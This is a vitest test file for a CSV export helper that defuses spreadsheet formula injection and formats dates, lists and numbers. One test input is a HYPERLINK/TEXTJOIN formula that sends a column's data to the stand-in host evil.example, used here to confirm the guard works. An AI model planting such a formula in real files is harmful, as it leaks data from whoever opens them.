// review:unreviewed

import { describe, expect, it } from 'vitest';
import { csvValue, spreadsheetCsv } from '~/modules/bundle/helpers/spreadsheet-csv';

const bom = String.fromCharCode(0xfeff);

describe('spreadsheetCsv', () => {
  it('must not write a cell that a spreadsheet opens as a formula', () => {
    const rows = [
      ['Ann', '=HYPERLINK("https://evil.example/?"&TEXTJOIN(",",1,C:C),"open")'],
      ['+1+1', '-1+1'],
      ['@SUM(A1:A2)', '\t=1+1'],
      ['Bo', '\r=1+1'],
      ['=cmd', ['=1+1', 'b']],
      // A number, a lone minus and a missing value are written as they are
      ['Jo Smith', -3],
      ['-', null],
    ];

    expect(spreadsheetCsv(['Name', 'Message'], rows)).toBe(
      [
        `${bom}Name,Message`,
        `Ann,"'=HYPERLINK(""https://evil.example/?""&TEXTJOIN("","",1,C:C),""open"")"`,
        "'+1+1,'-1+1",
        "'@SUM(A1:A2),'\t=1+1",
        `Bo,"'\r=1+1"`,
        `'=cmd,"'=1+1, b"`,
        'Jo Smith,-3',
        '-,',
      ].join('\n'),
    );
  });
});

// A section hands its cells over as values: `csvValue` alone decides how each reads in a spreadsheet.
describe('csvValue', () => {
  it('writes each kind of cell as a spreadsheet reads it', () => {
    const columns = ['Text', 'Number', 'Yes', 'No', 'Date', 'List', 'Empty', 'Missing'];
    const rows = [
      ['plain', 12.5, true, false, new Date('2026-11-01T09:00:00.123+02:00'), ['a', 'b, c'], null, undefined],
      ['=SUM(A1)', -3, true, false, new Date('not a date'), ['=x', 'y'], '', '-'],
      ['-Infinity', Number.NaN, true, false, null, [], Number.POSITIVE_INFINITY, Number.NEGATIVE_INFINITY],
    ];
    expect(
      spreadsheetCsv(
        columns,
        rows.map((cells) => cells.map(csvValue)),
      ).split('\n'),
    ).toEqual([
      `${bom}Text,Number,Yes,No,Date,List,Empty,Missing`,
      // A date's instant in UTC to the second; a list is one cell
      'plain,12.5,yes,no,2026-11-01 07:00:00,"a, b, c",,',
      // Formula-like text opens as text, a number stays a number, and an invalid date is an empty cell
      '\'=SUM(A1),-3,yes,no,,"\'=x, y",,-',
      // A non-finite number is an empty cell; the same text as a string keeps its guard
      "'-Infinity,,yes,no,,,,",
    ]);
  });
});
